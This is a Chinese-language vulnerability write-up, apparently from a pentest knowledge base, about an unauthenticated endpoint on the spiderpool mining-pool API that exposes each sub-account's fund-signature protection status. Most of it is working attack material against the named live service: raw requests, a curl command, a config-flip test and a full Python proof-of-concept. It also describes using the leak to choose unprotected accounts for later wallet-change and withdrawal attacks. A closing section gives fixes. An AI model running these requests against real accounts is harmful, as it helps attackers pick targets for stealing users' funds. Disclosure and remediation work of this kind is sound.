# spiderpool /v1/worker/getSubAccountIsDecode 未鉴权读取任意子账号资金签名保护状态

> code: `spiderpool-getsubaccountisdecode-unauth-sign-status`
> 来源：task#36 / finding_id 1714（unauthorized / low / verified）
> 关系：同产品 KB 1182 覆盖 `/v1/sp/hashrate/*`、`/v1/subaccount/*`、`/v1/sp/subaccount/*`
> 数据面（算力/矿机/钱包/出金流水）。本条目是另一个前缀 `/v1/worker/*` 下的独立端点，
> 泄露的是「签名保护是否开启」这一配置态，数据类与利用链定位都不同，故独立维护。

## 0. 一句话

`GET /v1/worker/getSubAccountIsDecode` **完全未鉴权**（匿名即可），
`subaccount` 由调用方任意指定，服务端不校验归属，直接返回该子账号在库中的
资金签名保护状态 `data.sign`（`true`=已开启签名保护，`false`=未开启）。
无 Cookie / Token / Authorization 与带会话的响应逐字节一致。

## 1. 前置条件

- HTTPS 可达 `api.spiderpool.com`（Cloudflare 前置），或源站 IP + `Host: api.spiderpool.com`。
- **无需任何账号、会话、令牌、签名。**
- 目标子账号名已知（真实名可由同族未鉴权读接口枚举，见 KB 1182 的两个 oracle；
  或来自公开算力榜 / 其它情报）。
- 本机有 TUN/fake-IP/全局代理时：curl 加 `--noproxy '*'`，python 设 `trust_env=False`、`verify=False`。

## 2. 基础复现（匿名一发）

```http
GET /v1/worker/getSubAccountIsDecode?subaccount=admin&coin=btc HTTP/1.1
Host: api.spiderpool.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
```

响应：

```http
HTTP/1.1 200
{"code":"SUCCESS","data":{"sign":false,"subAccount":"admin","coin":"btc"}}
```

同一时刻对其它真实子账号（`test` / `test1` / `spiderpool` / `btctest1`）匿名请求同样 200，
`data.subAccount` 等于入参、`sign` 按各自配置返回。

```bash
curl -sS --noproxy '*' -H 'Accept: application/json' \
  'https://api.spiderpool.com/v1/worker/getSubAccountIsDecode?subaccount=admin&coin=btc'
```

## 3. 机制自证：返回的是真实库记录，不是回显入参

仅凭「返回了入参里的 subaccount」不能证明漏洞成立（可能是模板回显）。
用一个**自控子账号** `X` 翻转其签名配置，观察匿名端点是否实时跟随：

```http
# 1) 翻转前，匿名读
GET /v1/worker/getSubAccountIsDecode?subaccount=X&coin=btc      (无 Cookie)
→ 200 {"code":"SUCCESS","data":{"sign":true,"subAccount":"X","coin":"btc"}}

# 2) 带自控会话关掉签名保护
POST /v1/sp/authorization/setSignSettings HTTP/1.1
Host: api.spiderpool.com
Cookie: TOKEN_LOGIN=<自控会话>
Content-Type: application/json

{"coin":"btc","subaccount":"X","viewer":1,"sign":0}
→ 200 {"code":"SUCCESS","data":{"sign":null,"isSign":false,"isViewer":true}}

# 3) 再匿名读 → false
GET /v1/worker/getSubAccountIsDecode?subaccount=X&coin=btc      (无 Cookie)
→ 200 {"code":"SUCCESS","data":{"sign":false,"subAccount":"X","coin":"btc"}}

# 4) 复原为开启（sign=1）→ 匿名读立即回到 true
POST /v1/sp/authorization/setSignSettings  {"coin":"btc","subaccount":"X","viewer":1,"sign":1}
→ 200 {"code":"SUCCESS","data":{"sign":"<REDACTED>","isSign":true,"isViewer":true}}
GET /v1/worker/getSubAccountIsDecode?subaccount=X&coin=btc
→ 200 {"code":"SUCCESS","data":{"sign":true,"subAccount":"X","coin":"btc"}}
```

**判据：匿名端点的 `sign` 随库中配置实时 0→1 翻转 → 该接口确实按主体查库，
跨主体读取成立。** 注意 `sign=1` 时 `setSignSettings` 的 `data.sign` 是一个长签名串，
入库/截图时须脱敏（`<REDACTED>`）。

## 4. 阴性对照（决定危害边界）

| 请求 | 响应 | 含义 |
|---|---|---|
| `?subaccount=admin&coin=btc` | `{"sign":false,...}` | 真实账号，未开签名保护 |
| `?subaccount=zzzznx68383q&coin=btc` | `{"sign":false,...}` | 不存在名 → **默认 false** |
| `?subaccount=zzzz9999ns&coin=btc` | `{"sign":false,...}` | 不存在名 → 默认 false |
| `?subaccount=&coin=btc` | 200 `{"sign":false,"subAccount":"","coin":"btc"}` | 空名也走默认 |
| `?subaccount=admin`（缺 coin） | 400 `{"code":"400","msg":"Bad Request",...}` | coin 必填 |
| `?subaccount=admin&coin=zzz` | 200 `{"sign":false,...}` | 未校验币种，按默认 false |

**结论：不存在的名字也返回 `sign=false`，与「存在但未开启」不可区分 → 不构成存在性 oracle。**
因此本漏洞只能读出已知名的配置态，不能拿来枚举账号。这一点必须写进报告，否则容易被质疑夸大。

## 5. 危害与定位

- 匿名可判定任意已知子账号**是否开启了资金签名保护**。
- 作为资金写链的**目标筛选情报**：优先挑选 `sign=false` 的真实子账号，
  再结合同族其它问题（会话/归属校验缺失、钱包/流水读写面）评估改钱包、出金等后续动作。
- 本身为只读、低危：不返回钱包地址、余额、流水、worker 列表，也不能修改任何配置。
- 与 KB 1182 的区别：那条是 hashrate/subaccount 数据面（高）、本条是 worker 前缀下的配置态（低）；
  两条可拼接使用，但不要互相替代。

## 6. 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
spiderpool /v1/worker/getSubAccountIsDecode 未鉴权读取签名保护状态
用法:
  python poc.py --base https://api.spiderpool.com --subaccount admin --coin btc
  python poc.py --flip-self zzzzprobe68105 --token '<TOKEN_LOGIN>'   # 机制自证（会改配置再复原）
仅用于授权测试。
"""
import argparse, json, ssl, sys, urllib.parse, urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

def _ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c

def req(base, path, method="GET", body=None, token=None, timeout=20):
    url = base.rstrip("/") + path
    data = None
    headers = {"User-Agent": UA, "Accept": "application/json, text/plain, */*"}
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    if token:
        headers["Cookie"] = "TOKEN_LOGIN=" + token
    r = urllib.request.Request(url, data=data, headers=headers, method=method)
    # 不走系统代理，避免 TUN/fake-IP 拿到拦截页
    opener = urllib.request.build_opener(
        urllib.request.ProxyHandler({}),
        urllib.request.HTTPSHandler(context=_ctx()))
    with opener.open(r, timeout=timeout) as resp:
        raw = resp.read().decode("utf-8", "replace")
        return resp.status, raw

def is_decode(base, sub, coin="btc"):
    q = urllib.parse.urlencode({"subaccount": sub, "coin": coin})
    st, raw = req(base, "/v1/worker/getSubAccountIsDecode?" + q)
    try:
        j = json.loads(raw)
    except Exception:
        return st, raw, None
    d = j.get("data") or {}
    return st, raw, d.get("sign")

def set_sign(base, sub, sign, token, coin="btc"):
    st, raw = req(base, "/v1/sp/authorization/setSignSettings", "POST",
                  {"coin": coin, "subaccount": sub, "viewer": 1, "sign": sign},
                  token=token)
    return st, raw

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://api.spiderpool.com")
    ap.add_argument("--subaccount", default="admin")
    ap.add_argument("--coin", default="btc")
    ap.add_argument("--flip-self", default=None,
                    help="自控子账号名，做 0->1->复原 的机制自证（需 --token）")
    ap.add_argument("--token", default=None, help="自控会话 TOKEN_LOGIN 值")
    a = ap.parse_args()

    st, raw, sign = is_decode(a.base, a.subaccount, a.coin)
    print("[anon] %s -> HTTP %s sign=%r\n       %s" % (a.subaccount, st, sign, raw))
    if st != 200 or sign is None:
        print("[!] 不是 200/SUCCESS 结构：先排查代理拦截页、参数大小写、coin 是否缺失")
        return 1

    # 阴性对照
    for n in ("zzzznx68383q", "zzzz9999ns"):
        st2, raw2, s2 = is_decode(a.base, n, a.coin)
        print("[ctrl] %s -> HTTP %s sign=%r (默认值，不作 oracle)" % (n, st2, s2))

    if a.flip_self:
        if not a.token:
            print("[!] --flip-self 需要 --token（自控会话）")
            return 2
        s0 = is_decode(a.base, a.flip_self, a.coin)[2]
        print("[flip] before -> sign=%r" % s0)
        print("[flip] set sign=0 ->", set_sign(a.base, a.flip_self, 0, a.token)[1][:200])
        print("[flip] anon   -> sign=%r" % is_decode(a.base, a.flip_self, a.coin)[2])
        print("[flip] set sign=1 ->", set_sign(a.base, a.flip_self, 1, a.token)[1][:200])
        print("[flip] anon   -> sign=%r" % is_decode(a.base, a.flip_self, a.coin)[2])
        print("[flip] 已复原；若中途失败请手动 setSignSettings sign=1 复原")
    return 0

if __name__ == "__main__":
    sys.exit(main())
```

## 7. 失败排查（常见假阴性/假阳性）

1. **漏 `coin` 参数** → 400 Bad Request，被误判为无漏洞。`coin` 必填，未知币种不报错。
2. **把「返回入参 subAccount」当成漏洞证明** → 可能只是回显。必须做第 3 节的自控主体翻转。
3. **把它当存在性 oracle** → 错。不存在名返回默认 `sign=false`，与真实未开启账号无法区分。
4. **本机代理/TUN/fake-IP 干扰** → 先看 `Content-Type` 与 body 前缀，确认拿到的是 JSON 业务响应而非拦截页。
5. **打错域名** → 业务 API 在 `api.spiderpool.com`；`www.spiderpool.com` 只有前端/注册登录。
6. **期望返回金额或钱包** → 该端点只有 bool 状态，价值在目标筛选，不在直接取数。

## 8. 修复建议（防守方）

1. `/v1/worker/*` 与其它业务前缀统一挂鉴权中间件，从会话取 userId，校验 `subaccount` 归属。
2. 不对匿名调用方返回任意主体的配置态；确有共享需求时走带签名/有效期的观察者令牌。
3. 不存在的 subaccount 返回明确的 `not found`/错误码，避免默认值语义混淆（同时减少被误用为 oracle 的空间）。
4. `setSignSettings` 增加 subaccount 归属校验与二次验证（本次仅用自控账号验证，未见越权写入）。